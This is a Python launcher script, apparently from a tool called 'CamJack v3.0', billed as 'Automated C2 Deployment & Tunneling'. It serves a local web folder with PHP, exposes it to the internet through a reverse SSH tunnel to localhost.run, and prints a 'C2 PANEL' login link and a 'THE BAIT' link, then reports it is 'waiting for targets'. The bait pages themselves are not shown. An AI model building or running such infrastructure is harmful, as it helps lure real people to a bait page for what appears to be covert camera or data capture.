#!/usr/bin/env python3
import os
import sys
import time
import subprocess
import signal

# --- TERMINAL COLORS ---
C = '\033[96m' # Cyan
G = '\033[92m' # Green
R = '\033[91m' # Red
W = '\033[0m'  # White

def banner():
    os.system('clear')
    print(f"""{C}
   ____                     _            _    
  / ___|__ _ _ __ ___      | | __ _  ___| | __
 | |   / _` | '_ ` _ \  _  | |/ _` |/ __| |/ /
 | |__| (_| | | | | | || |_| | (_| | (__|   < 
  \____\__,_|_| |_| |_| \___/ \__,_|\___|_|\_\\ v3.0
    
    [::] Automated C2 Deployment & Tunneling [::]
    {W}""")

def cleanup(signum, frame):
    print(f"\n{R}[!] Caught Ctrl+C. Shutting down infrastructure...{W}")
    try:
        php_process.terminate()
        tunnel_process.terminate()
    except:
        pass
    print(f"{G}[+] Clean exit. Stay frosty.{W}")
    sys.exit(0)

# Bind Ctrl+C to the cleanup function to prevent zombie processes
signal.signal(signal.SIGINT, cleanup)

def main():
    global php_process, tunnel_process
    
    banner()
    
    # 1. Check if the /web/ directory exists so we don't crash
    if not os.path.exists("web"):
        print(f"{R}[-] Error: /web/ directory missing. Check your structure.{W}")
        sys.exit(1)

    # 2. Start the Local PHP Server
    print(f"{C}[*] Spinning up local PHP server on port 8080...{W}")
    php_process = subprocess.Popen(
        ['php', '-S', 'localhost:8080', '-t', 'web'],
        stdout=subprocess.DEVNULL, 
        stderr=subprocess.DEVNULL
    )
    time.sleep(1) # Give PHP a second to bind to the port

    # 3. Start the Public Tunnel (Using localhost.run via native SSH)
    print(f"{C}[*] Requesting public reverse tunnel...{W}")
    print(f"{G}[+] Waiting for secure URL generation...{W}\n")
    
    # We capture the output to extract the live URL for you
    tunnel_process = subprocess.Popen(
        ['ssh', '-R', '80:localhost:8080', 'nokey@localhost.run', '-T', '-n'],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True
    )

    # 4. The Live Console Loop
    try:
        for line in tunnel_process.stdout:
            # Parse the output to grab the exact URL
            if "tunneled with tls termination" in line:
                url = line.split()[-1]
                print(f"{G}===================================================={W}")
                print(f"{C}[+] C2 PANEL   : {W} {url}/login.php")
                print(f"{C}[+] THE BAIT   : {W} {url}/Live/")
                print(f"{G}===================================================={W}")
                print(f"\n{C}[*] Infrastructure is LIVE. Waiting for targets...{W}")
                print(f"{C}[*] Press Ctrl+C to terminate.{W}")
    except Exception as e:
        print(f"{R}[-] Tunnel dropped: {e}{W}")

if __name__ == "__main__":
    main()